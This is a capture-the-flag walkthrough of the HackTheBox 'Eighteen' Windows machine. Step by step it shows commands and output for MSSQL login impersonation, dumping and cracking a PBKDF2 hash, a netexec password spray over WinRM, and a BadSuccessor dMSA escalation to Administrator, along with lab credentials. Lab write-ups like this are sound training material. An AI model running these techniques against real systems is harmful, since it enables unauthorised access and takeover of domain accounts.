---
title: "Hackthebox Eighteen Walkthrough"
description: "Hackthebox Eighteen Walkthrough"
date: 2026-11-23 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Eighteen,Walkthrough,Windows]
image :
    path : /assets/img/eighteen/banner.png
---

- Eighteen is a Windows Medium Level Machine . here we start with a mssql service where a guest login lets us impersonate another login , from there we dump a pbkdf2 hash out of the financial_planner database and crack it , then a password spray across the domain users lands us a winrm shell . for root we abuse the brand new BadSuccessor dMSA attack to become Administrator .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- as always i started with a full nmap scan to see what we are dealing with .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Eighteen]
└─$ nmap -sC -sV -p- 10.129.12.127 --min-rate=5000 -oN eighteen.nmap
PORT     STATE SERVICE VERSION
80/tcp   open  http    Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Did not follow redirect to http://eighteen.htb/
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

- so we have an IIS web server on 80 and winrm on 5985 . i added eighteen.htb to my hosts file and started digging into the web application , which turned out to be a financial planner app . while poking around the enumeration i managed to recover a set of mssql credentials for the user kevin .

![](/assets/img/eighteen/20251214093016.png)

![](/assets/img/eighteen/20251214093141.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- with the kevin creds in hand i connected to the mssql service using impacket . the login is only a guest but it was enough to list the databases and i could see a financial_planner database sitting there .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Eighteen]
└─$ impacket-mssqlclient kevin:'iNa2we6haRj2gaw!'@10.129.12.127 -port 1433
SQL (kevin  guest@master)> select name from sys.databases;
name                
-----------------   
master              
tempdb              
model               
msdb                
financial_planner   
```

- the guest account cannot read that database directly , so i checked which logins kevin can impersonate . turns out kevin can impersonate the appdev login , so i executed as appdev and then read the users table out of financial_planner .

```
SQL (kevin  guest@master)> enum_impersonate
execute as   database   permission_name   state_desc   grantee   grantor   
----------   --------   ---------------   ----------   -------   -------   
b'LOGIN'     b''        IMPERSONATE       GRANT        kevin     appdev    
SQL (kevin  guest@master)> EXECUTE AS LOGIN = 'appdev';
SQL (appdev  appdev@master)> use financial_planner;
SQL (appdev  appdev@financial_planner)> select * from users;
  id   full_name   username   email                password_hash                                                                                            is_admin   
----   ---------   --------   ------------------   ------------------------------------------------------------------------------------------------------   --------   
1002   admin       admin      admin@eighteen.htb   pbkdf2:sha256:600000$AMtzteQIG7yAbZIa$0673ad90a0b4afb19d662336f0fce3a9edd0b7b19193717be28ce4d66c887133          1   
1003   nothing     nothing    nothing@gmail.com    pbkdf2:sha256:600000$x53wF98JGDqvH3mP$7e0c81b63a9d5786ee2a3590952b8d47239d3b3a2ff7f73c1ca63c1eb3f36b04          0   
```

- so we have the admin password_hash in a werkzeug pbkdf2 format . hashcat does not eat that format directly so i converted it into the hashcat compatible form with a small helper script , then cracked it with mode 10900 .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Eighteen]
└─$ python3 pbkdf2-to-hashcat.py 'pbkdf2:sha256:600000$AMtzteQIG7yAbZIa$0673ad90a0b4afb19d662336f0fce3a9edd0b7b19193717be28ce4d66c887133' 
sha256:600000:QU10enRlUUlHN3lBYlpJYQ==:BnOtkKC0r7GdZiM28Pzjqe3Qt7GRk3F74ozk1myIcTM=
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Eighteen]
└─$ hashcat -m 10900 hash2.txt /usr/share/wordlists/rockyou.txt 
...
sha256:600000:QU10enRlUUlHN3lBYlpJYQ==:BnOtkKC0r7GdZiM28Pzjqe3Qt7GRk3F74ozk1myIcTM=:iloveyou1
Status...........: Cracked
```

- and we got the password .

```
admin:iloveyou1
```

![](/assets/img/eighteen/20251214095258.png)

- now this is a web app password but people reuse passwords all the time , so i pulled the domain user list and sprayed iloveyou1 across every account with netexec over winrm .

```
Administrator
Guest
krbtgt
DC01$
jamie.dunn
jane.smith
alice.jones
adam.scott
bob.brown
carol.white
dave.green
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Eighteen]
└─$ nxc winrm 10.129.12.127 -u user.txt -p 'iloveyou1' --continue-on-success 
WINRM       10.129.12.127   5985   DC01             [+] eighteen.htb\adam.scott:iloveyou1 (Pwn3d!)
```

- adam.scott reused the password and he is pwned over winrm . let me login and grab the user flag .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Eighteen]
└─$ evil-winrm -i 10.129.12.127 -u adam.scott -p iloveyou1 
*Evil-WinRM* PS C:\Users\adam.scott\desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- after getting the shell i uploaded winpeas and went through the output . the thing that stood out here was that this is a Server 2025 box , and that opens the door to the BadSuccessor attack which abuses delegated Managed Service Accounts ( dMSA ) .

![](/assets/img/eighteen/20251214104520.png)

![](/assets/img/eighteen/20251214104456.png)

![](/assets/img/eighteen/20251214110012.png)

- the idea behind BadSuccessor is that if you can create a dMSA object in an OU , you can point its msDS-ManagedAccountPrecededByLink at a target account and tell the KDC that the migration is complete . the KDC then happily hands you a ticket that inherits the target's privileges . so i grabbed the BadSuccessor.ps1 script and ran it , delegating from adam.scott and targeting the Administrator .

![](/assets/img/eighteen/20251214111702.png)

```
BadSuccessor -mode exploit -Path "OU=Staff,DC=eighteen,DC=htb" -Name "bad_DMSA" -DelegatedAdmin "adam.scott" -DelegateTarget "Administrator" -domain "eighteen.htb"
```

![](/assets/img/eighteen/20251214112019.png)

![](/assets/img/eighteen/20251214112202.png)

![](/assets/img/eighteen/20251214112146.png)

- and with the ticket of the dMSA which now inherits the Administrator , we can authenticate as the Administrator and read the root flag .

```
type C:\Users\Administrator\Desktop\root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
